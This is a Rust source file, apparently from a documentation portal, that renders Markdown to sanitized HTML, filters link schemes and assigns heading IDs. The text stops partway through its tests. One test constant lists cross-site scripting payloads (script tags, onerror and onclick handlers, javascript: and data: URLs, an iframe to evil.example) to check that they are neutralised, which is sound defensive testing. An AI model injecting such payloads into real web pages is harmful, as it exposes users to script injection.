use std::collections::{HashMap, HashSet};
use std::ops::Range;

use ammonia::Builder;
use pulldown_cmark::{html, BlockQuoteKind, CodeBlockKind, Event, Options, Parser, Tag, TagEnd};
use serde::{Deserialize, Serialize};

use crate::db::provenance::LineSpan;

pub(crate) const SOURCE_CHANGE_ATTR: &str = "data-lekton-source-change";

/// Represents a heading in the document for table of contents.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub struct TocHeading {
    /// The heading text content.
    pub text: String,
    /// The heading level (1-6, corresponding to h1-h6).
    pub level: u8,
    /// Auto-generated ID for anchor links (slugified text).
    pub id: String,
}

/// Class of the scroll container wrapped around every Markdown table.
pub const TABLE_SCROLL_CLASS: &str = "lekton-table-scroll";
/// Name of that container: a named, focusable region so keyboard users can
/// scroll a wide table.
pub const TABLE_SCROLL_LABEL: &str = "Scrollable table";

/// Render a raw Markdown string to sanitized HTML with heading anchor IDs.
///
/// Supports GitHub Flavored Markdown (GFM) features: tables,
/// footnotes, strikethrough, task lists, and smart punctuation.
/// Automatically adds IDs to h2-h6 headings for anchor navigation.
pub fn render_markdown(raw: &str) -> String {
    render_markdown_with_sanitizer(raw, |_| {})
}

/// [`render_markdown`] with the sanitizer adjusted by `customize`, for a page
/// that rewrites attributes while sanitizing (document links, see
/// [`crate::rendering::link_transform::render_web_html`]).
pub fn render_markdown_with_sanitizer(
    raw: &str,
    customize: impl FnOnce(&mut Builder<'static>),
) -> String {
    render_markdown_with_line_spans(raw, None, customize)
}

pub(crate) fn render_markdown_with_line_spans(
    raw: &str,
    attribution: Option<(&[LineSpan], &str)>,
    customize: impl FnOnce(&mut Builder<'static>),
) -> String {
    let html_output = match attribution {
        Some((spans, stamp)) if !is_html_body(raw) => render_attributed_body(raw, spans, stamp),
        _ => body_to_html(raw),
    };

    #[cfg(feature = "ssr")]
    let html_output = apply_syntax_highlighting(&html_output);

    // Post-process to add IDs to headings, then sanitize to strip any raw HTML from the source
    let mut sanitizer = sanitizer();
    customize(&mut sanitizer);
    sanitizer
        .clean(&add_heading_ids_simple(&html_output))
        .to_string()
}

/// Marks a page that was saved as rendered: releases up to 0.47 did it when only
/// its title or another field was changed in the editor.
const SAVED_HIGHLIGHTING: &str = "<span class=\"hl-";

/// A page for the visual editor. What readers don't see stays (comments,
/// `lekton:` links), so that the editor page notices when TipTap would lose it.
pub fn render_for_editor(raw: &str) -> String {
    let mut sanitizer = sanitizer();
    sanitizer.add_url_schemes(&["lekton"]).strip_comments(false);
    if raw.contains(SAVED_HIGHLIGHTING) {
        sanitizer.rm_tags(&["span"]);
    }
    let html = sanitizer
        .clean(&add_heading_ids_simple(&body_to_html(raw)))
        .to_string();
    // TipTap drops a line break that stands alone between two elements, joining
    // their words or lines of code: hence a space, and code without highlighting.
    // The break that ends the code would show as an empty line.
    html.split_inclusive("</pre>")
        .map(|part| match part.split_once("<pre") {
            Some((text, code)) => format!(
                "{}<pre{}",
                text.replace('\n', " "),
                code.replace("\n</code>", "</code>")
            ),
            None => part.replace('\n', " "),
        })
        .collect()
}

/// A stored body as HTML, not sanitized yet.
fn body_to_html(raw: &str) -> String {
    if is_html_body(raw) {
        raw.to_string()
    } else {
        render_events(Parser::new_ext(raw, MARKDOWN_OPTIONS))
    }
}

/// Only events whose entire range belongs to one change get a marker.
fn render_attributed_body(raw: &str, spans: &[LineSpan], stamp: &str) -> String {
    let line_breaks: Vec<_> = raw.match_indices('\n').map(|(index, _)| index).collect();
    let line = |byte| line_breaks.partition_point(|end| *end < byte) as u32 + 1;
    let mut skipped = 0;
    let events = Parser::new_ext(raw, MARKDOWN_OPTIONS)
        .into_offset_iter()
        .flat_map(|(event, range)| {
            match &event {
                Event::Start(Tag::CodeBlock(_) | Tag::Image { .. }) => skipped += 1,
                Event::End(TagEnd::CodeBlock | TagEnd::Image) => skipped -= 1,
                _ => {}
            }
            if skipped == 0 && matches!(event, Event::Text(_) | Event::Code(_)) && !range.is_empty()
            {
                let from = line(range.start);
                let to = line(range.end - 1);
                let index = spans.partition_point(|span| span.to <= from);
                if let Some(span) = spans
                    .get(index)
                    .filter(|span| span.from <= from && to < span.to)
                {
                    let marker = format!("<span {SOURCE_CHANGE_ATTR}=\"{stamp}{}\">", span.change);
                    return vec![
                        Event::InlineHtml(marker.into()),
                        event,
                        Event::InlineHtml("</span>".into()),
                    ];
                }
            }
            vec![event]
        });
    render_events(events)
}

/// Whether a stored body is HTML, as the visual editor saves it, and not
/// Markdown. The Markdown parser ends an HTML block at a blank line, so inside
/// a code block it would read the rest of the page as Markdown.
///
/// Markdown can only follow the HTML after a blank line, or right on the next
/// line when the page starts with `<pre>` or `<img>`.
pub fn is_html_body(raw: &str) -> bool {
    let first_tag = raw
        .strip_prefix('<')
        .and_then(|rest| rest.split(|c: char| !c.is_ascii_alphanumeric()).next());
    if first_tag.is_some() && raw.contains(SAVED_HIGHLIGHTING) {
        return true;
    }
    let may_hold_markdown: fn(&str) -> bool = match first_tag {
        Some(
            "p" | "h1" | "h2" | "h3" | "h4" | "h5" | "h6" | "ul" | "ol" | "blockquote" | "hr"
            | "div",
        ) => |html| html.lines().skip(1).any(|line| line.trim().is_empty()),
        Some("pre" | "img") if raw.ends_with('>') => |html| html.contains('\n'),
        _ => return false,
    };
    !raw.split("</pre>")
        .map(|part| part.split("<pre").next().unwrap_or_default())
        .any(may_hold_markdown)
}

/// The headings of a Markdown page with the ids they have on the rendered page,
/// each with the byte offset where it starts. Those written as HTML are left
/// out, but they count when repeated ids are numbered.
#[cfg(feature = "ssr")]
pub(crate) fn markdown_headings(body: &str) -> Vec<(usize, TocHeading)> {
    const OFFSET: &str = "data-offset";
    let events = Parser::new_ext(body, MARKDOWN_OPTIONS)
        .into_offset_iter()
        .map(|(event, range)| match event {
            Event::Start(Tag::Heading {
                level,
                id,
                classes,
                mut attrs,
            }) => {
                let offset = range.start.to_string().into();
                attrs.insert(0, (OFFSET.into(), Some(offset)));
                Event::Start(Tag::Heading {
                    level,
                    id,
                    classes,
                    attrs,
                })
            }
            // Only the parser says where a heading is, not the page.
            Event::Html(html) => Event::Html(html.replace(OFFSET, "").into()),
            Event::InlineHtml(html) => Event::InlineHtml(html.replace(OFFSET, "").into()),
            other => other,
        });
    let html = add_heading_ids_simple(&render_events(events));
    html_headings(&html)
        .filter_map(|(start, heading)| {
            let (tag, _) = html[start..].split_once('>')?;
            let (_, value) = tag.split_once(&format!(" {OFFSET}=\""))?;
            Some((value.split_once('"')?.0.parse().ok()?, heading))
        })
        .collect()
}

/// Render Markdown to HTML that is safe by construction, for the browser
/// (chat answers): raw HTML in the source is shown as text, link and image
/// targets are limited to web, mail and in-page addresses, and heading
/// attributes are dropped. It needs no HTML sanitizer, which keeps one (and
/// its HTML parser) out of the WASM bundle; the server keeps
/// [`render_markdown`], whose sanitizer also governs documents and lessons.
pub fn render_markdown_escaped(raw: &str) -> String {
    let events = Parser::new_ext(raw, MARKDOWN_OPTIONS).map(neutralize_event);
    add_heading_ids_simple(&render_events(events))
}

/// The portal's Markdown dialect, shared by everything that must read an
/// answer or document the way the renderer does.
pub(crate) const MARKDOWN_OPTIONS: Options = Options::ENABLE_TABLES
    .union(Options::ENABLE_FOOTNOTES)
    .union(Options::ENABLE_STRIKETHROUGH)
    .union(Options::ENABLE_TASKLISTS)
    .union(Options::ENABLE_SMART_PUNCTUATION)
    .union(Options::ENABLE_HEADING_ATTRIBUTES)
    .union(Options::ENABLE_GFM);

/// Makes one source event harmless without a sanitizer (see
/// [`render_markdown_escaped`]).
fn neutralize_event(event: Event<'_>) -> Event<'_> {
    match event {
        Event::Html(html) | Event::InlineHtml(html) => Event::Text(html),
        Event::Start(Tag::Link {
            link_type,
            dest_url,
            title,
            id,
        }) => Event::Start(Tag::Link {
            link_type,
            dest_url: safe_url(dest_url),
            title,
            id,
        }),
        Event::Start(Tag::Image {
            link_type,
            dest_url,
            title,
            id,
        }) => Event::Start(Tag::Image {
            link_type,
            dest_url: safe_url(dest_url),
            title,
            id,
        }),
        // `{onclick=…}` would otherwise become an attribute.
        Event::Start(Tag::Heading { level, .. }) => Event::Start(Tag::Heading {
            level,
            id: None,
            classes: vec![],
            attrs: vec![],
        }),
        other => other,
    }
}

/// Keeps relative, in-page and web/mail URLs; anything with another scheme
/// (`javascript:`, `data:`, …) becomes `#`. Browsers ignore whitespace and
/// control characters inside a scheme, so those are dropped before reading it.
fn safe_url(url: pulldown_cmark::CowStr<'_>) -> pulldown_cmark::CowStr<'_> {
    let compact: String = url
        .chars()
        .filter(|c| !c.is_ascii_whitespace() && !c.is_control())
        .collect();
    let scheme_end = compact.find(':');
    let path_start = compact.find(['/', '?', '#']);
    let scheme = match (scheme_end, path_start) {
        (Some(colon), Some(path)) if colon > path => None,
        (Some(colon), _) => Some(compact[..colon].to_ascii_lowercase()),
        (None, _) => None,
    };
    match scheme.as_deref() {
        None | Some("http" | "https" | "mailto" | "tel") => url,
        Some(_) => "#".into(),
    }
}

/// The portal's Markdown events to HTML: Mermaid blocks, callouts and
/// scrollable tables.
pub(crate) fn render_events<'a>(parser: impl Iterator<Item = Event<'a>>) -> String {
    let mut in_mermaid = false;
    let transformed = parser.flat_map(|event| -> Vec<Event<'_>> {
        if in_mermaid {
            match event {
                Event::End(TagEnd::CodeBlock) => {
                    in_mermaid = false;
                    vec![Event::Html("</pre>".into())]
                }
                Event::Text(text) => vec![Event::Html(escape_html(&text).into())],
                _ => vec![],
            }
        } else {
            match event {
                Event::Start(Tag::CodeBlock(CodeBlockKind::Fenced(ref lang)))
                    if lang.as_ref() == "mermaid" =>
                {
                    in_mermaid = true;
                    vec![Event::Html("<pre class=\"mermaid\">".into())]
                }
                Event::Start(Tag::BlockQuote(Some(kind))) => {
                    let (class, title) = callout_meta(kind);
                    vec![Event::Html(
                        format!(
                            "<blockquote class=\"{class}\"><p class=\"callout-title\">{title}</p>"
                        )
                        .into(),
                    )]
                }
                Event::End(TagEnd::BlockQuote(Some(_))) => {
                    vec![Event::Html("</blockquote>".into())]
                }
                // Wide tables scroll inside their own box instead of
                // widening the whole page on narrow screens.
                Event::Start(Tag::Table(alignments)) => vec![
                    Event::Html(
                        format!(
                            "<div class=\"{TABLE_SCROLL_CLASS}\" tabindex=\"0\" role=\"region\" aria-label=\"{TABLE_SCROLL_LABEL}\">"
                        )
                        .into(),
                    ),
                    Event::Start(Tag::Table(alignments)),
                ],
                Event::End(TagEnd::Table) => {
                    vec![Event::End(TagEnd::Table), Event::Html("</div>".into())]
                }
                other => vec![other],
            }
        }
    });

    let mut html_output = String::new();
    html::push_html(&mut html_output, transformed);
    html_output
}

/// Sanitize HTML to prevent XSS, while preserving safe GFM-generated attributes.
///
/// Extends ammonia's default allowlist with:
/// - `class` on `<pre>` and `<code>` (mermaid blocks and syntax highlighting)
/// - `id` on headings (anchor navigation)
/// - `id`/`name` on `<a>` (manual in-page anchor targets, e.g. `<a id="git_repo"></a>`)
/// - `<input>` with `type`/`disabled`/`checked` (GFM task list checkboxes)
/// - the table scroll container class on `<div>` (no other `div` classes)
///
/// Also used to sanitize LLM-generated HTML (Learn mode lessons), so the same
/// XSS allowlist governs every HTML surface in the app.
pub fn sanitize_html(html: &str) -> String {
    sanitizer().clean(html).to_string()
}

/// The [`sanitize_html`] allowlist, before cleaning.
fn sanitizer() -> Builder<'static> {
    let mut builder = Builder::default();
    builder
        .add_tag_attributes("pre", &["class", "data-cb-init"])
        .add_tag_attributes("code", &["class"])
        .add_tag_attributes("a", &["id", "name"])
        .add_tags(&["span"])
        .add_tag_attributes("span", &["class"])
        .add_tag_attributes("h1", &["id"])
        .add_tag_attributes("h2", &["id"])
        .add_tag_attributes("h3", &["id"])
        .add_tag_attributes("h4", &["id"])
        .add_tag_attributes("h5", &["id"])
        .add_tag_attributes("h6", &["id"])
        .add_tags(&["input"])
        .add_tag_attributes("input", &["type", "disabled", "checked"])
        .add_tag_attributes("blockquote", &["class"])
        .add_tag_attributes("p", &["class"])
        .add_allowed_classes("div", &[TABLE_SCROLL_CLASS])
        .add_tag_attribute_values("div", "tabindex", &["0"])
        .add_tag_attribute_values("div", "role", &["region"])
        .add_tag_attribute_values("div", "aria-label", &[TABLE_SCROLL_LABEL]);
    builder
}

fn callout_meta(kind: BlockQuoteKind) -> (&'static str, &'static str) {
    match kind {
        BlockQuoteKind::Note => ("markdown-alert-note", "Note"),
        BlockQuoteKind::Tip => ("markdown-alert-tip", "Tip"),
        BlockQuoteKind::Important => ("markdown-alert-important", "Important"),
        BlockQuoteKind::Warning => ("markdown-alert-warning", "Warning"),
        BlockQuoteKind::Caution => ("markdown-alert-caution", "Caution"),
    }
}

pub(crate) fn escape_html(s: &str) -> String {
    s.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
        .replace('"', "&quot;")
}

/// Give each heading of a page an id that no other has: its explicit one
/// (`{#id}`), or the slug of its text. An id that repeats is numbered in page
/// order (`example`, `example-1`), so a link to the first keeps working when the
/// page gets a second.
///
/// H1 included: some sources use `#` for their sections, and chat citations link
/// to those anchors.
pub(crate) fn add_heading_ids_simple(html: &str) -> String {
    struct Heading<'a> {
        /// Where the attributes are, in `html`.
        attributes: Range<usize>,
        /// The attributes without the id.
        others: [&'a str; 2],
        id: String,
        explicit: bool,
    }
    let headings: Vec<Heading> = html
        .match_indices("<h")
        .filter_map(|(tag, _)| {
            let start = tag + 3;
            let level = html.get(tag + 2..start)?;
            let (attributes, rest) = html[start..].split_once('>')?;
            let is_heading = matches!(level, "1" | "2" | "3" | "4" | "5" | "6")
                && (attributes.is_empty() || attributes.starts_with(char::is_whitespace));
            if !is_heading {
                return None;
            }
            let (others, id, explicit) = match attributes.split_once(" id=") {
                Some((before, value)) => {
                    let (id, after) = value.strip_prefix('"')?.split_once('"')?;
                    ([before, after], id.to_string(), true)
                }
                None => {
                    let (text, _) = rest.split_once(&format!("</h{level}>"))?;
                    ([attributes, ""], slugify(&strip_html_tags(text)), false)
                }
            };
            Some(Heading {
                attributes: start..start + attributes.len(),
                others,
                // A text of symbols only has no slug.
                id: if id.is_empty() { "section".into() } else { id },
                explicit,
            })
        })
        .collect();

    let explicit: HashSet<&str> = headings
        .iter()
        .filter(|heading| heading.explicit)
        .map(|heading| heading.id.as_str())
        .collect();
    let wanted: HashSet<&str> = headings.iter().map(|heading| heading.id.as_str()).collect();
    let mut unused = wanted.clone();
    let mut last_number: HashMap<&str, usize> = HashMap::new();
    let mut result = String::with_capacity(html.len());
    let mut copied = 0;
    for heading in &headings {
        let id = heading.id.as_str();
        result.push_str(&html[copied..heading.attributes.start]);
        result.push_str(&format!(" id=\"{id}"));
        if (!heading.explicit && explicit.contains(id)) || !unused.remove(id) {
            let number = last_number.entry(id).or_default();
            // Not the id of a heading that is called `Example 1`.
            *number += 1;
            while wanted.contains(format!("{id}-{number}").as_str()) {
                *number += 1;
            }
            result.push_str(&format!("-{number}"));
        }
        result.push('"');
        result.extend(heading.others);
        copied = heading.attributes.end;
    }
    result.push_str(&html[copied..]);
    result
}

/// Strip HTML tags from text for ID generation.
fn strip_html_tags(text: &str) -> String {
    let mut result = String::new();
    let mut in_tag = false;

    for ch in text.chars() {
        match ch {
            '<' => in_tag = true,
            '>' => in_tag = false,
            _ if !in_tag => result.push(ch),
            _ => {}
        }
    }

    result.trim().to_string()
}

/// The headings of rendered HTML that have an id and a text, in page order,
/// each with the byte offset of its tag.
pub(crate) fn html_headings(html: &str) -> impl Iterator<Item = (usize, TocHeading)> + '_ {
    html.match_indices("<h").filter_map(|(start, _)| {
        let (tag, rest) = html[start + 2..].split_once('>')?;
        let level = match tag.as_bytes().first()? {
            digit @ b'1'..=b'6' => digit - b'0',
            _ => return None,
        };
        let (id, _) = tag.split_once(" id=\"")?.1.split_once('"')?;
        let text = strip_html_tags(rest.split_once("</h")?.0);
        let heading = TocHeading {
            text: decode_html_entities(&text),
            level,
            id: decode_html_entities(id),
        };
        (!text.is_empty()).then_some((start, heading))
    })
}

/// The h2 and h3 headings of a rendered page, for its table of contents (h1 is
/// typically the page title). Read from the HTML, so that each entry links to
/// the id its heading really has, whatever the body is written in.
pub fn extract_headings(html: &str) -> Vec<TocHeading> {
    html_headings(html)
        .map(|(_, heading)| heading)
        .filter(|heading| matches!(heading.level, 2 | 3))
        .collect()
}

/// Convert text to a URL-safe slug for anchor IDs.
pub(crate) fn slugify(text: &str) -> String {
    text.to_lowercase()
        .chars()
        .map(|c| {
            if c.is_alphanumeric() {
                c
            } else {
                '-' // Convert all non-alphanumeric chars to dash
            }
        })
        .collect::<String>()
        .split('-')
        .filter(|s| !s.is_empty())
        .collect::<Vec<_>>()
        .join("-")
}

fn decode_html_entities(s: &str) -> String {
    s.replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&#39;", "'")
        .replace("&#x27;", "'")
        .replace("&nbsp;", "\u{a0}")
        // Last, or an escaped `&amp;lt;` would be decoded twice.
        .replace("&amp;", "&")
}

/// Post-process rendered HTML to apply server-side syntax highlighting to fenced code blocks.
///
/// Finds `<pre><code class="language-LANG">...</code></pre>` patterns,
/// decodes HTML entities, runs syntect's `ClassedHTMLGenerator`, then re-emits
/// the block with highlighted `<span class="...">` tokens.  Unknown languages
/// are left untouched.
#[cfg(feature = "ssr")]
fn apply_syntax_highlighting(html: &str) -> String {
    use std::sync::OnceLock;
    use syntect::html::{ClassStyle, ClassedHTMLGenerator};
    use syntect::parsing::SyntaxSet;
    use syntect::util::LinesWithEndings;

    // two-face bundles bat's syntax set: a superset of syntect's defaults that
    // adds TOML, TypeScript, Dockerfile, INI, HCL, GraphQL, etc.
    static SS: OnceLock<SyntaxSet> = OnceLock::new();
    let ss = SS.get_or_init(two_face::syntax::extra_newlines);

    const NEEDLE: &str = "<pre><code class=\"language-";

    let mut result = String::with_capacity(html.len() + html.len() / 4);
    let mut pos = 0;

    while pos < html.len() {
        match html[pos..].find(NEEDLE) {
            None => {
                result.push_str(&html[pos..]);
                break;
            }
            Some(rel) => {
                let abs = pos + rel;
                result.push_str(&html[pos..abs]);

                let after_needle = abs + NEEDLE.len();

                // Extract language name (up to closing quote)
                let Some(lang_end) = html[after_needle..].find('"') else {
                    result.push_str(NEEDLE);
                    pos = abs + NEEDLE.len();
                    continue;
                };
                let lang = &html[after_needle..after_needle + lang_end];

                // Content starts after `">`
                let content_start = after_needle + lang_end + 2;
                let Some(code_end_rel) = html[content_start..].find("</code></pre>") else {
                    result.push_str(NEEDLE);
                    pos = abs + NEEDLE.len();
                    continue;
                };
                let content_end = content_start + code_end_rel;
                let encoded = &html[content_start..content_end];
                pos = content_end + "</code></pre>".len();

                result.push_str("<pre><code class=\"language-");
                result.push_str(lang);
                result.push_str("\">");

                let syntax = find_syntax(ss, lang);

                match syntax {
                    // Escaped code has no `<`: this block is already highlighted,
                    // in a page once saved from its rendered HTML.
                    Some(syntax) if !encoded.contains('<') => {
                        let code = decode_html_entities(encoded);
                        // SpacedPrefixed avoids collisions with Tailwind utility
                        // classes like `.block`, `.meta`, `.storage`, etc.
                        let mut gen = ClassedHTMLGenerator::new_with_class_style(
                            syntax,
                            ss,
                            ClassStyle::SpacedPrefixed { prefix: "hl-" },
                        );
                        for line in LinesWithEndings::from(&code) {
                            let _ = gen.parse_html_for_line_which_includes_newline(line);
                        }
                        result.push_str(&gen.finalize());
                    }
                    _ => result.push_str(encoded),
                }

                result.push_str("</code></pre>");
            }
        }
    }

    result
}

/// Resolve a fenced code block language tag to a syntax definition.
///
/// Handles common tags that don't match any syntax name or file extension
/// (`shell`, `console`, `jsonc`, `env`, …) and Rustdoc-style attributes
/// such as `rust,ignore`.
#[cfg(feature = "ssr")]
fn find_syntax<'a>(
    ss: &'a syntect::parsing::SyntaxSet,
    lang: &str,
) -> Option<&'a syntect::parsing::SyntaxReference> {
    let lang = lang.split(',').next().unwrap_or(lang).to_ascii_lowercase();
    let token = match lang.as_str() {
        "shell" | "console" | "shellsession" | "sh-session" | "terminal" => "bash",
        "jsonc" | "json5" | "jsonl" | "ndjson" | "geojson" => "json",
        "conf" | "cfg" => "ini",
        "docker" | "containerfile" => "dockerfile",
        "kt" | "kts" => "kotlin",
        "proto" => "protobuf",
        "gql" => "graphql",
        "py" => "python",
        "rs" => "rust",
        "md" => "markdown",
        "patch" => "diff",
        other => other,
    };
    ss.find_syntax_by_token(token)
        .or_else(|| ss.find_syntax_by_extension(token))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_heading_has_an_id_of_its_own() {
        let ids = |markdown: &str| -> Vec<String> {
            html_headings(&render_markdown(markdown))
                .map(|(_, heading)| heading.id)
                .collect()
        };
        assert_eq!(
            ids("## Create\n\n### Example\n\n## Delete\n\n### Example\n\n#### `Example`"),
            ["create", "example", "delete", "example-1", "example-2"]
        );
        // The number is not the id of another heading, before or after it.
        assert_eq!(
            ids("# Step\n\n# Step\n\n# Step 1\n\n# Step"),
            ["step", "step-2", "step-1", "step-3"]
        );
        // An explicit id stays where the author put it, unless it is there twice.
        assert_eq!(
            ids("## Setup\n\n## Prepare {#setup}\n\n## Again {#setup}\n\n## 3. Flux {#_flux}"),
            ["setup-1", "setup", "setup-2", "_flux"]
        );
        // As do headings written as HTML, with other attributes, or in symbols.
        assert_eq!(
            ids("<h2>Setup</h2>\n\n## Setup\n\n## Notes {.wide}\n\n<h3 class=\"x\" id=\"end\">End</h3>\n\n## ???"),
            ["setup", "setup-1", "notes", "end", "section"]
        );
        // Not a heading.
        assert_eq!(
            add_heading_ids_simple("<hr><header>x</header>"),
            "<hr><header>x</header>"
        );
    }

    #[cfg(feature = "ssr")]
    #[test]
    fn markdown_headings_are_found_with_the_ids_of_the_page() {
        let page = "<h3>Example</h3>\n\n## Create\n\n```sh\n# no\n```\n\n<!--\n## No\n-->\n\n\
            ### Example\n\n- # In a list\n\n<h2 data-offset=\"999\">Raw</h2>\n\nÈ\n\nTitle\n===\n\n### Example {.wide}\n";
        let found: Vec<_> = markdown_headings(page)
            .into_iter()
            .map(|(start, heading)| (page[start..].lines().next().unwrap(), heading.id))
            .collect();
        let expected = [
            ("## Create", "create"),
            ("### Example", "example-1"),
            ("# In a list", "in-a-list"),
            ("Title", "title"),
            ("### Example {.wide}", "example-2"),
        ];
        assert_eq!(found, expected.map(|(line, id)| (line, id.to_string())));
        let html = render_markdown(page);
        for (_, id) in expected {
            assert_eq!(html.matches(&format!("id=\"{id}\"")).count(), 1, "{id}");
        }
    }

    const HOSTILE: &[&str] = &[
        "<script>alert(1)</script>",
        "Hi <img src=x onerror=alert(1)> there",
        "<iframe src=\"https://evil.example\"></iframe>",
        "[click](javascript:alert(1))",
        "[click](JaVa\tScRiPt:alert(1))",
        "[click]( javascript:alert(1))",
        "![x](data:text/html;base64,PHNjcmlwdD4=)",
        "[ref]\n\n[ref]: javascript:alert(1)",
        "# Title {onclick=alert(1) .x #y}",
        "<a href=\"javascript:alert(1)\">x</a>",
        "<div onmouseover=\"alert(1)\">hover</div>",
    ];

    /// The markup of every real tag in `html` (escaped text has no `<`).
    fn tags(html: &str) -> Vec<String> {
        html.split('<')
            .skip(1)
            .map(|rest| {
                rest.split('>')
                    .next()
                    .unwrap_or_default()
                    .to_ascii_lowercase()
            })
            .collect()
    }

    #[test]
    fn escaped_rendering_neutralises_hostile_markdown() {
        for source in HOSTILE {
            let html = render_markdown_escaped(source);
            for tag in tags(&html) {
                let name = tag
                    .split([' ', '/'])
                    .find(|part| !part.is_empty())
                    .unwrap_or_default();
                assert!(
                    !["script", "iframe", "object", "embed", "style", "div"].contains(&name),
                    "{source:?} produced <{tag}>"
                );
                assert!(
                    !tag.contains("javascript:") && !tag.contains("data:"),
                    "{source:?} produced <{tag}>"
                );
                assert!(
                    !tag.split_whitespace()
                        .skip(1)
                        .any(|attribute| attribute.starts_with("on")),
                    "{source:?} produced <{tag}>"
                );
            }
        }
    }

    #[test]
    fn escaped_rendering_keeps_markdown_and_safe_links() {
        let html = render_markdown_escaped(
            "## Setup\n\nSee [the guide](/docs/guide#install), [site](https://example.com) or [mail](mailto:a@b.c).\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n```mermaid\ngraph TD; A-->B\n```\n\n> [!NOTE]\n> Careful\n\n- [x] done",
        );
        assert!(html.contains("<h2 id=\"setup\">Setup</h2>"));
        assert!(html.contains("href=\"/docs/guide#install\""));
        assert!(html.contains("href=\"https://example.com\""));
        assert!(html.contains("href=\"mailto:a@b.c\""));
        assert!(html.contains(TABLE_SCROLL_CLASS));
        assert!(html.contains("<pre class=\"mermaid\">graph TD; A--&gt;B"));
        assert!(html.contains("markdown-alert-note"));
        assert!(html.contains("checkbox"));
        // Raw HTML is shown, not interpreted.
        assert!(render_markdown_escaped("a <b>bold</b> word").contains("&lt;b&gt;bold&lt;/b&gt;"));
    }

    #[test]
    fn escaped_rendering_agrees_with_the_sanitised_rendering_on_ordinary_markdown() {
        let source = "# Answer\n\nUse **bold**, `code` and a [link](/docs/a).\n\n1. one\n2. two";
        // The sanitizer only adds `rel` to links, which matters for new
        // windows; these links open in place.
        assert_eq!(
            sanitize_html(&render_markdown_escaped(source))
                .replace(" rel=\"noopener noreferrer\"", ""),
            render_markdown_escaped(source)
        );
    }

    #[test]
    fn test_basic_paragraph() {
        let result = render_markdown("Hello, world!");
        assert_eq!(result.trim(), "<p>Hello, world!</p>");
    }

    #[test]
    fn test_heading() {
        let result = render_markdown("# Title");
        assert_eq!(result.trim(), "<h1 id=\"title\">Title</h1>");
    }

    #[test]
    fn test_bold_and_italic() {
        let result = render_markdown("**bold** and *italic*");
        assert!(result.contains("<strong>bold</strong>"));
        assert!(result.contains("<em>italic</em>"));
    }

    #[test]
    fn test_code_block() {
        let input = "```rust\nfn main() {}\n```";
        let result = render_markdown(input);
        assert!(result.contains("<code"));
        // syntect wraps tokens in separate spans, so "fn main()" is not a contiguous string
        assert!(result.contains("fn") && result.contains("main"));
    }

    #[cfg(feature = "ssr")]
    #[test]
    fn test_code_block_highlights_extra_languages() {
        for (lang, code, scope) in [
            ("toml", "[server]\nport = 8080\n", "hl-toml"),
            ("ts", "const x: number = 1;\n", "hl-ts"),
            ("typescript", "let s: string;\n", "hl-ts"),
            ("dockerfile", "FROM rust:1\n", "hl-dockerfile"),
            ("ini", "[a]\nb=1\n", "hl-ini"),
            ("hcl", "resource \"a\" \"b\" {}\n", "hl-terraform"),
            ("graphql", "query { a }\n", "hl-graphql"),
        ] {
            let result = render_markdown(&format!("```{lang}\n{code}```"));
            assert!(
                result.contains(scope),
                "{lang} block should be highlighted, got: {result}"
            );
        }
    }

    #[cfg(feature = "ssr")]
    #[test]
    fn test_code_block_language_aliases() {
        for (lang, scope) in [
            ("shell", "hl-shell"),
            ("console", "hl-shell"),
            ("jsonc", "hl-json"),
            ("env", "hl-env"),
            ("terraform", "hl-terraform"),
            ("rust,ignore", "hl-rust"),
            ("JSON", "hl-json"),
            ("docker", "hl-dockerfile"),
            ("kt", "hl-kotlin"),
            ("proto", "hl-proto"),
            ("gql", "hl-graphql"),
        ] {
            let result = render_markdown(&format!("```{lang}\nx = 1\n```"));
            assert!(
                result.contains(scope),
                "{lang} should resolve to {scope}, got: {result}"
            );
        }
    }

    #[cfg(feature = "ssr")]
    #[test]
    fn test_code_block_unknown_language_left_plain() {
        let result = render_markdown("```nosuchlang\na < b\n```");
        assert!(result.contains("language-nosuchlang"));
        assert!(result.contains("a &lt; b"));
        assert!(!result.contains("hl-"));
    }

    #[test]
    fn test_unordered_list() {
        let input = "- item 1\n- item 2\n- item 3";
        let result = render_markdown(input);
        assert!(result.contains("<ul>"));
        assert!(result.contains("<li>item 1</li>"));
    }

    #[test]
    fn test_table() {
        let input = "| A | B |\n|---|---|\n| 1 | 2 |";
        let result = render_markdown(input);
        assert!(result.contains("<table>"));
        assert!(result.contains("<td>1</td>"));
    }

    #[test]
    fn tables_are_wrapped_in_a_scroll_container() {
        let input = "Intro\n\n| A | B |\n|---|---|\n| 1 | 2 |\n\nAfter";
        let result = render_markdown(input);
        let open = result
            .find("<div class=\"lekton-table-scroll\" tabindex=\"0\" role=\"region\" aria-label=\"Scrollable table\"><table>")
            .expect("table wrapped in the scroll container");
        let close = result
            .find("</table>\n</div>")
            .expect("wrapper closed after the table");
        assert!(open < close);
        assert!(result.ends_with("<p>After</p>\n"));
    }

    #[test]
    fn sanitizer_keeps_only_the_table_scroll_class_on_divs() {
        let result = sanitize_html(
            "<div class=\"lekton-table-scroll fixed inset-0\">a</div><div class=\"hero\">b</div>",
        );
        assert!(result.contains("<div class=\"lekton-table-scroll\">a</div>"));
        assert!(!result.contains("fixed"));
        assert!(!result.contains("hero"));
    }

    #[test]
    fn sanitizer_keeps_only_the_table_region_attribute_values() {
        let result = sanitize_html(
            "<div class=\"lekton-table-scroll\" tabindex=\"0\" role=\"region\" aria-label=\"Scrollable table\">a</div>\
             <div tabindex=\"-1\" role=\"dialog\" aria-label=\"Other\">b</div>",
        );
        assert!(result.contains("tabindex=\"0\" role=\"region\" aria-label=\"Scrollable table\""));
        assert!(!result.contains("dialog") && !result.contains("-1") && !result.contains("Other"));
    }

    #[test]
    fn test_strikethrough() {
        let result = render_markdown("~~deleted~~");
        assert!(result.contains("<del>deleted</del>"));
    }

    #[test]
    fn test_task_list() {
        let input = "- [x] done\n- [ ] not done";
        let result = render_markdown(input);
        assert!(result.contains("type=\"checkbox\""));
        assert!(result.contains("done"));
    }

    #[test]
    fn test_links() {
        let result = render_markdown("[Lekton](https://example.com)");
        // ammonia adds rel="noopener noreferrer" to external links
        assert!(result.contains("href=\"https://example.com\""));
        assert!(result.contains("Lekton"));
    }

    #[test]
    fn test_lekton_uri_href_dropped_by_default() {
